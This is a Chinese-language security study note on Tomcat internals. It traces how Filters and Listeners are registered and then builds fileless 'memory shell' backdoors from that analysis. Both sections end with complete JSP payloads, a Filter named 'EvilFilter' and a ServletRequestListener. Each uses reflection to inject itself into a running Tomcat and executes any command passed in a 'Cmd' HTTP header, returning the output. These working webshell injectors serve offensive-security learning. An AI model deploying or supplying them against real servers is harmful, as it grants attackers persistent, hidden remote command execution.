---
title: Tomcat Filter & Listener 内存马分析
date: 2026-12-07
summary: Java 安全知识点的原理与利用链学习笔记。
category: Java 安全
tags: [Java, Tomcat, 内存马, Filter, Listener]
---

# Filter加载流程分析
修改 pom.xml 添加如下 package
```maven
<dependency>
    <groupId>org.apache.tomcat</groupId>
    <artifactId>tomcat-catalina</artifactId>
    <version>8.5.82</version>
</dependency>
```
然后编写一个filter
```java
package com.example.demo1;  
  
import javax.servlet.*;  
import javax.servlet.annotation.*;  
import java.io.IOException;  
  
@WebFilter(filterName="testFilter",urlPatterns = "/*")  
public class doFilter implements Filter {  
  
    public void doFilter(ServletRequest req, ServletResponse res, FilterChain filterfchain)throws IOException,ServletException {  
    System.out.println("testFilter");  
        filterfchain.doFilter(req,res);  
    }  
  
    @Override  
    public void init(FilterConfig filterConfig) throws ServletException {  
        Filter.super.init(filterConfig);  
    }  
  
    @Override  
    public void destroy() {  
        Filter.super.destroy();  
    }  
}
```
如果要分析如何去找到这个内存马的链子,就必须知道他的注册流程,所以我们在dofilter打断点跟进
调用栈:
```
at com.example.demo1.doFilter.doFilter(doFilter.java:12)
at org.apache.catalina.core.ApplicationFilterChain.internalDoFilter(ApplicationFilterChain.java:193)
at org.apache.catalina.core.ApplicationFilterChain.doFilter(ApplicationFilterChain.java:166)
at org.apache.catalina.core.StandardWrapperValve.invoke(StandardWrapperValve.java:197)
at org.apache.catalina.core.StandardContextValve.invoke(StandardContextValve.java:97)
at org.apache.catalina.authenticator.AuthenticatorBase.invoke(AuthenticatorBase.java:543)
at org.apache.catalina.core.StandardHostValve.invoke(StandardHostValve.java:135)
at org.apache.catalina.valves.ErrorReportValve.invoke(ErrorReportValve.java:92)
at org.apache.catalina.valves.AbstractAccessLogValve.invoke(AbstractAccessLogValve.java:698)
at org.apache.catalina.core.StandardEngineValve.invoke(StandardEngineValve.java:78)
at org.apache.catalina.connector.CoyoteAdapter.service(CoyoteAdapter.java:367)
at org.apache.coyote.http11.Http11Processor.service(Http11Processor.java:639)
at org.apache.coyote.AbstractProcessorLight.process(AbstractProcessorLight.java:65)
at org.apache.coyote.AbstractProtocol$ConnectionHandler.process(AbstractProtocol.java:882)
at org.apache.tomcat.util.net.NioEndpoint$SocketProcessor.doRun(NioEndpoint.java:1693)
at org.apache.tomcat.util.net.SocketProcessorBase.run(SocketProcessorBase.java:49)
at org.apache.tomcat.util.threads.ThreadPoolExecutor.runWorker(ThreadPoolExecutor.java:1191)
at org.apache.tomcat.util.threads.ThreadPoolExecutor$Worker.run(ThreadPoolExecutor.java:659)
at org.apache.tomcat.util.threads.TaskThread$WrappingRunnable.run(TaskThread.java:61)
at java.lang.Thread.run(Thread.java:748)
```
我们从`at org.apache.catalina.core.StandardWrapperValve.invoke(StandardWrapperValve.java:197)`看起.
这里执行了filterchian.doFilter
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261207163906.png)
往上走我们可以看得到这个filterChain是如何定义的
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261207164008.png)
于是我们可以打个断点看看这个`createFilterChain`做了什么
```java
public static ApplicationFilterChain createFilterChain(ServletRequest request,  
        Wrapper wrapper, Servlet servlet) {  
  
    // If there is no servlet to execute, return null  
    if (servlet == null) {  
        return null;  
    }  
  
    // Create and initialize a filter chain object  
    ApplicationFilterChain filterChain = null;  
    if (request instanceof Request) {  
        Request req = (Request) request;  
        if (Globals.IS_SECURITY_ENABLED) {  
            // Security: Do not recycle  
            filterChain = new ApplicationFilterChain();  
        } else {  
            filterChain = (ApplicationFilterChain) req.getFilterChain();  
            if (filterChain == null) {  
                filterChain = new ApplicationFilterChain();  
                req.setFilterChain(filterChain);  
            }  
        }  
    } else {  
        // Request dispatcher in use  
        filterChain = new ApplicationFilterChain();  
    }  
  
    filterChain.setServlet(servlet);  
    filterChain.setServletSupportsAsync(wrapper.isAsyncSupported());  
  
    // Acquire the filter mappings for this Context  
    StandardContext context = (StandardContext) wrapper.getParent();  
    FilterMap filterMaps[] = context.findFilterMaps();  
  
    // If there are no filter mappings, we are done  
    if ((filterMaps <mark> null) || (filterMaps.length </mark> 0)) {  
        return filterChain;  
    }  
  
    // Acquire the information we will need to match filter mappings  
    DispatcherType dispatcher =  
            (DispatcherType) request.getAttribute(Globals.DISPATCHER_TYPE_ATTR);  
  
    String requestPath = null;  
    Object attribute = request.getAttribute(Globals.DISPATCHER_REQUEST_PATH_ATTR);  
    if (attribute != null){  
        requestPath = attribute.toString();  
    }  
  
    String servletName = wrapper.getName();  
  
    // Add the relevant path-mapped filters to this filter chain  
    for (FilterMap filterMap : filterMaps) {  
        if (!matchDispatcher(filterMap, dispatcher)) {  
            continue;  
        }  
        if (!matchFiltersURL(filterMap, requestPath)) {  
            continue;  
        }  
        ApplicationFilterConfig filterConfig = (ApplicationFilterConfig)  
                context.findFilterConfig(filterMap.getFilterName());  
        if (filterConfig == null) {  
            // FIXME - log configuration problem  
            continue;  
        }  
        filterChain.addFilter(filterConfig);  
    }  
  
    // Add filters that match on servlet name second  
    for (FilterMap filterMap : filterMaps) {  
        if (!matchDispatcher(filterMap, dispatcher)) {  
            continue;  
        }  
        if (!matchFiltersServlet(filterMap, servletName)) {  
            continue;  
        }  
        ApplicationFilterConfig filterConfig = (ApplicationFilterConfig)  
                context.findFilterConfig(filterMap.getFilterName());  
        if (filterConfig == null) {  
            // FIXME - log configuration problem  
            continue;  
        }  
        filterChain.addFilter(filterConfig);  
    }  
  
    // Return the completed filter chain  
    return filterChain;  
}
```
整体的逻辑:
- 判断有没有Servlet服务,没有就返回null
- 首先从 Request 对象中获取 filterChain, 如果 filterChain 不存在, 就自己新建一个ApplicationFilterChain对象
- 获取上下文过滤器映射数组(FilterMap),FilterMaps对象中存储的是各Filter的名称路径等信息
- 遍历FilterMap,通过`filterMap.getFilterName()` 从 `context` 中寻找对应的 `FilterConfig` 并且添加至 `filterChain`

然后我们接着往下看到doFilter方法
```java
public void doFilter(ServletRequest request, ServletResponse response)  
    throws IOException, ServletException {  
  
    if( Globals.IS_SECURITY_ENABLED ) {  
		.......
    } else {  
        internalDoFilter(request,response);  
    }  
}
```
这里先判断了是否打开了安全模式,然后最后调用了`internalDoFilter`方法,我们跟进
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261207172102.png)
这里就是遍历filter数组里的filterConfig对象,然后通过getFilter获得filter实例,然后调用dofilter方法.
:::note
这里与 StandardContext 相关的有两个方法: findFilterMaps 和 findFilterConfig, 可以说这两个方法决定了我们的 Filter 能否成功添加到至 filterChain 并被调用
:::
## findFilterMaps
所以我们先跟进findFilterMaps
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261207174039.png)
跟进filterMaps,是ContextFilterMaps的一个实例.
```java
private final ContextFilterMaps filterMaps = new ContextFilterMaps();
```

针对这个filterMaps有两个比较重要的方法`addFilterMap`和`addFilterMapBefore`
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261207184213.png)
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261207184245.png)
还有一个remove的方法我们就不需要去看了,因为我们只需要添加filtermaps.
其中,这两个add方法都用了`validateFilterMap`方法,跟进
```java
private void validateFilterMap(FilterMap filterMap) {  
    // Validate the proposed filter mapping  
    String filterName = filterMap.getFilterName();  
    String[] servletNames = filterMap.getServletNames();  
    String[] urlPatterns = filterMap.getURLPatterns();  
    if (findFilterDef(filterName) <mark> null) {  
        throw new IllegalArgumentException  
            (sm.getString("standardContext.filterMap.name", filterName));  
    }  
  
    if (!filterMap.getMatchAllServletNames() &&  
        !filterMap.getMatchAllUrlPatterns() &&  
        (servletNames.length </mark> 0) && (urlPatterns.length == 0)) {  
        throw new IllegalArgumentException  
            (sm.getString("standardContext.filterMap.either"));  
    }  
    for (String urlPattern : urlPatterns) {  
        if (!validateURLPattern(urlPattern)) {  
            throw new IllegalArgumentException  
                    (sm.getString("standardContext.filterMap.pattern",  
                            urlPattern));  
        }  
    }  
}
```
这里我们注意,最开始进行的if判断,findFilterDef如果为空的话会直接抛出exception
然后findFilterDef方法如下,filterDefs是一个Hashmap类型,并且存在`addFilterDef`方法
```java
public FilterDef findFilterDef(String filterName) {  
    synchronized (filterDefs) {  
        return filterDefs.get(filterName);  
    }  
}
```

## findFilterConfig
接下来看到findFilterConfig方法
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261207185709.png)
filterConfigs 的本质也是 HashMap
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261207185815.png)
但是对于filterConfigs的操作只有filterStart和filterStop,这两个方法只有在启动和停止tomcat的时候才会被调用,所以我们只能通过反射来修改filterConfig

## 构造内存马链条
 根据以上的分析,我们很清晰的了解到我们要做的事情就是注入一个Filter到FilterMaps中,让tomcat去执行这个doFIlter方法从而执行命令
 那么,因为前文出现的各种变量比较多,所以我们需要梳理一下:
 - FilterMap: 存在 filterName 和 urlPatterns 属性, 对应 Filter 的名称和匹配规则
    
- FilterConfig: 这里具体指 ApplicationFilterConfig, 存在 Filter 和 FilterDef 属性, 其中 Filter 在构造函数中通过 filterDef.getFilter() 取得
    
- FilterDef: 存在 filter filterClass filterName 属性, 其中 filter 为被调用的 Filter 实例
    

然后是位于 StandardContext 中的以 filter 开头的属性

- filterMaps: 本质为 Array, 存放 FilterMap
    
- filterConfigs: 本质为 HashMap, key 为 filterMap 的 filterName, value 为对应的 FilterConfig
    
- filterDefs: 本质为 HashMap, key 为 filterMap 的 filterName, value 为对应的 FilterDef
最后内存马如下:
```java
<%@ page import="java.lang.reflect.*" %>
<%@ page import="org.apache.catalina.core.StandardContext" %>
<%@ page import="java.util.Map" %>
<%@ page import="org.apache.tomcat.util.descriptor.web.FilterDef" %>
<%@ page import="org.apache.tomcat.util.descriptor.web.FilterMap" %>
<%@ page import="org.apache.catalina.core.ApplicationFilterConfig" %>
<%@ page import="org.apache.catalina.Context" %>
<%@ page import="org.apache.catalina.core.ApplicationContext" %>
<%@ page import="java.io.*" %>
<%

    // 获取 StandardContext
    ServletContext servletContext = request.getSession().getServletContext();
    Field appctxField = servletContext.getClass().getDeclaredField("context");
    appctxField.setAccessible(true);
    ApplicationContext applicationContext = (ApplicationContext) appctxField.get(servletContext);
    Field stdctxField = applicationContext.getClass().getDeclaredField("context");
    stdctxField.setAccessible(true);
    StandardContext standardContext = (StandardContext) stdctxField.get(applicationContext);

    // 获取 FilterConfigs
    Field filterConfigsField = standardContext.getClass().getDeclaredField("filterConfigs");
    filterConfigsField.setAccessible(true);
    Map filterConfigs = (Map) filterConfigsField.get(standardContext);

    // 编写 Filter
    String filterName = "EvilFilter";

    if (filterConfigs.get(filterName) == null){
        // 这里使用了匿名类的形式来定义 Filter
        Filter filter = new Filter() {
            @Override
            public void init(FilterConfig filterConfig) throws ServletException {
            }
            @Override
            public void destroy() {
            }
            @Override
            public void doFilter(ServletRequest servletRequest, ServletResponse servletResponse, FilterChain filterChain) throws IOException, ServletException {
                HttpServletRequest httpServletRequest = (HttpServletRequest) servletRequest;
                PrintWriter pw = servletResponse.getWriter();
                String cmd = httpServletRequest.getHeader("Cmd");
                if (cmd != null){
                    Process process = Runtime.getRuntime().exec(cmd);
                    InputStream input = process.getInputStream();
                    BufferedReader br = new BufferedReader(new InputStreamReader(input));
                    String line = null;
                    while ((line = br.readLine()) != null){
                        pw.write(line);
                    }
                    br.close();
                    input.close();
                    pw.write("\n");
                }
                filterChain.doFilter(servletRequest, servletResponse);
            }
        };

        // 创建 FilterDef
        FilterDef filterDef = new FilterDef();
        filterDef.setFilterName(filterName);
        filterDef.setFilterClass(filter.getClass().getName());
        filterDef.setFilter(filter);

        // 添加 FilterDef
        standardContext.addFilterDef(filterDef);

        // 创建 FilterMap
        FilterMap filterMap = new FilterMap();
        filterMap.setFilterName(filterName);
        filterMap.addURLPattern("/*");
        filterMap.setDispatcher(DispatcherType.REQUEST.name());

        // 添加 FilterMap 到首位
        standardContext.addFilterMapBefore(filterMap);

        // 因为 ApplicationFilterConfig 的构造方法是不带 public 的, 即默认的作用域为 package, 所以我们需要通过反射来实例化该对象
        Constructor constructor = ApplicationFilterConfig.class.getDeclaredConstructor(Context.class, FilterDef.class);
        constructor.setAccessible(true);
        ApplicationFilterConfig applicationFilterConfig = (ApplicationFilterConfig) constructor.newInstance(standardContext, filterDef);
        
        // 添加 FilterConfig
        filterConfigs.put(filterName, applicationFilterConfig);

        out.print("inject success");
    }
%>
```
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261207191808.png)


# Listener内存马分析
因为内存马特性,所以我们用`ServletRequestListener`接口
listener实现一个demo:
```java
package com.example.listenertrojan;  
  
import javax.servlet.ServletRequestEvent;  
import javax.servlet.ServletRequestListener;  
import javax.servlet.annotation.*;  
  
@WebListener  
public class TestListener implements ServletRequestListener {  
    public TestListener(){  
  
    }  
    @Override  
    public void requestDestroyed(ServletRequestEvent sre) {  
  
    }  
  
    @Override  
    public void requestInitialized(ServletRequestEvent sre) {  
        System.out.println("test listener");  
    }  
}
```
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261207231843.png)
然后我们打上断点进行跟踪,调用栈如下:
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261207232032.png)
我们从`StandarHostValue`跟进
```java
@Override  
public final void invoke(Request request, Response response)  
    throws IOException, ServletException {  
  
    // Select the Context to be used for this Request  
    Context context = request.getContext();  
    if (context == null) {  
        // Don't overwrite an existing error  
        if (!response.isError()) {  
            response.sendError(404);  
        }  
        return;  
    }  
  
    if (request.isAsyncSupported()) {  
        request.setAsyncSupported(context.getPipeline().isAsyncSupported());  
    }  
  
    boolean asyncAtStart = request.isAsync();  
  
    try {  
        context.bind(Globals.IS_SECURITY_ENABLED, MY_CLASSLOADER);  
  
        if (!asyncAtStart && !context.fireRequestInitEvent(request.getRequest())) {  
            // Don't fire listeners during async processing (the listener  
            // fired for the request that called startAsync()).            // If a request init listener throws an exception, the request            // is aborted.            return;  
        }  
  
        // Ask this Context to process this request. Requests that are  
        // already in error must have been routed here to check for        // application defined error pages so DO NOT forward them to the the        // application for processing.        try {  
            if (!response.isErrorReportRequired()) {  
                context.getPipeline().getFirst().invoke(request, response);  
            }  
        } catch (Throwable t) {  
            ExceptionUtils.handleThrowable(t);  
            container.getLogger().error("Exception Processing " + request.getRequestURI(), t);  
            // If a new error occurred while trying to report a previous  
            // error allow the original error to be reported.            if (!response.isErrorReportRequired()) {  
                request.setAttribute(RequestDispatcher.ERROR_EXCEPTION, t);  
                throwable(request, response, t);  
            }  
        }  
  
        // Now that the request/response pair is back under container  
        // control lift the suspension so that the error handling can        // complete and/or the container can flush any remaining data        response.setSuspended(false);  
  
        Throwable t = (Throwable) request.getAttribute(RequestDispatcher.ERROR_EXCEPTION);  
  
        // Protect against NPEs if the context was destroyed during a  
        // long running request.        if (!context.getState().isAvailable()) {  
            return;  
        }  
  
        // Look for (and render if found) an application level error page  
        if (response.isErrorReportRequired()) {  
            // If an error has occurred that prevents further I/O, don't waste time  
            // producing an error report that will never be read            AtomicBoolean result = new AtomicBoolean(false);  
            response.getCoyoteResponse().action(ActionCode.IS_IO_ALLOWED, result);  
            if (result.get()) {  
                if (t != null) {  
                    throwable(request, response, t);  
                } else {  
                    status(request, response);  
                }  
            }  
        }  
  
        if (!request.isAsync() && !asyncAtStart) {  
            context.fireRequestDestroyEvent(request.getRequest());  
        }  
    } finally {  
        // Access a session (if present) to update last accessed time, based  
        // on a strict interpretation of the specification        if (ACCESS_SESSION) {  
            request.getSession(false);  
        }  
  
        context.unbind(Globals.IS_SECURITY_ENABLED, MY_CLASSLOADER);  
    }  
}
```
从 request 中获取 StandardContext, 然后经过一系列的判断, 调用 context 的 fireRequestInitEvent 方法
于是跟进
```java
public boolean fireRequestInitEvent(ServletRequest request) {  
  
    Object instances[] = getApplicationEventListeners();  
  
    if ((instances != null) && (instances.length > 0)) {  
  
        ServletRequestEvent event =  
                new ServletRequestEvent(getServletContext(), request);  
  
        for (Object instance : instances) {  
            if (instance == null) {  
                continue;  
            }  
            if (!(instance instanceof ServletRequestListener)) {  
                continue;  
            }  
            ServletRequestListener listener = (ServletRequestListener) instance;  
  
            try {  
                listener.requestInitialized(event);  
            } catch (Throwable t) {  
                ExceptionUtils.handleThrowable(t);  
                getLogger().error(sm.getString(  
                        "standardContext.requestListener.requestInit",  
                        instance.getClass().getName()), t);  
                request.setAttribute(RequestDispatcher.ERROR_EXCEPTION, t);  
                return false;  
            }  
        }  
    }  
    return true;  
}
```
首先调用`getApplicationEventListeners`来得到instances数组,接着判断instances是否为空,如果不为空就新建一个`ServletRequestEvent`对象,之后遍历instances,将每一个instance转换成`ServletRequestListener`对象然后每个instance调用`requestInitialized`方法进行初始化.
所以我们要先跟进`getApplicationEventListeners()`到底做了什么
```java
@Override  
public Object[] getApplicationEventListeners() {  
    return applicationEventListenersList.toArray();  
}
```
其中,applicationEventListenerList是一个列表,然后也提供了set和add的方法
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261208000407.png)
那么我们只需要获取 StandardContext, 然后调用 addApplicationEventListener 并传入自定义的 Listener 实例即可成功注入内存马

因为ServletRequestListeners没有ServletRequest 和 ServletResponse,所以没办法传入和输出,所以我们要找可以利用的request和response来处理
先查看ServletRequestEvent
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261208134451.png)
我们可以看到这里ServletRequestEvent的request是`RequestFacade`的实例
从变量我们也可以看到,并且source是`ContextFacade`
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261208134630.png)
所以我们要去看一下`RequestFacade`的定义,从中找到可以利用的request和response
可以看到实现了HttpServletRequest的接口,然后这个HttpServletRequest其实就是原生Request的封装
所以可以直接使用
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261208135241.png)
在构造方法中存在
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261208135607.png)
也就是实现了`Request`的对象,而恰好,Request中存在response和request,所以最后我们可以控制输入和输出了
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261208135956.png)
最后内存马如下:
```
<%@ page import="java.lang.reflect.*" %>  
<%@ page import="org.apache.catalina.core.ApplicationContext" %>  
<%@ page import="org.apache.catalina.core.StandardContext" %>  
<%@ page import="org.apache.catalina.connector.RequestFacade" %>  
<%@ page import="org.apache.catalina.connector.Request" %>  
<%@ page import="org.apache.catalina.connector.Response" %>  
<%@ page import="java.io.PrintWriter" %>  
<%@ page import="java.io.InputStream" %>  
<%@ page import="java.io.BufferedReader" %>  
<%@ page import="java.io.InputStreamReader" %>  
<%  
  
    // 获取 StandardContext  
    ServletContext servletContext = request.getSession().getServletContext();  
    Field appctxField = servletContext.getClass().getDeclaredField("context");  
    appctxField.setAccessible(true);  
    ApplicationContext applicationContext = (ApplicationContext) appctxField.get(servletContext);  
    Field stdctxField = applicationContext.getClass().getDeclaredField("context");  
    stdctxField.setAccessible(true);  
    StandardContext standardContext = (StandardContext) stdctxField.get(applicationContext);  
  
    // 创建 Listener  
    ServletRequestListener servletRequestListener = new ServletRequestListener() {  
        @Override  
        public void requestDestroyed(ServletRequestEvent sre) {  
  
        }  
  
        @Override  
        public void requestInitialized(ServletRequestEvent sre){  
            try {  
                // 获取 request 和 response  
                RequestFacade requestFacade = (RequestFacade) sre.getServletRequest();  
                Field requestField = RequestFacade.class.getDeclaredField("request");  
                requestField.setAccessible(true);  
                Request request = (Request) requestField.get(requestFacade);  
                Response response = request.getResponse();  
  
                response.setCharacterEncoding("utf-8");  
                PrintWriter pw = response.getWriter();  
                String cmd = request.getHeader("Cmd");  
                if (cmd != null){  
                    Process process = Runtime.getRuntime().exec(cmd);  
                    InputStream input = process.getInputStream();  
                    BufferedReader br = new BufferedReader(new InputStreamReader(input));  
                    String line = null;  
                    while ((line = br.readLine()) != null){  
                        pw.write(line);  
                    }  
                    pw.write("\n");  
                }  
            } catch (Exception e){  
                e.printStackTrace();  
            }  
        }  
    };  
  
    // 添加 Listener  
    standardContext.addApplicationEventListener(servletRequestListener);  
  
    out.println("inject success");  
%>`
```
![](/img/Tomcat-Filter-Listener-内存马分析/Pasted%20image%2020261208143121.png)


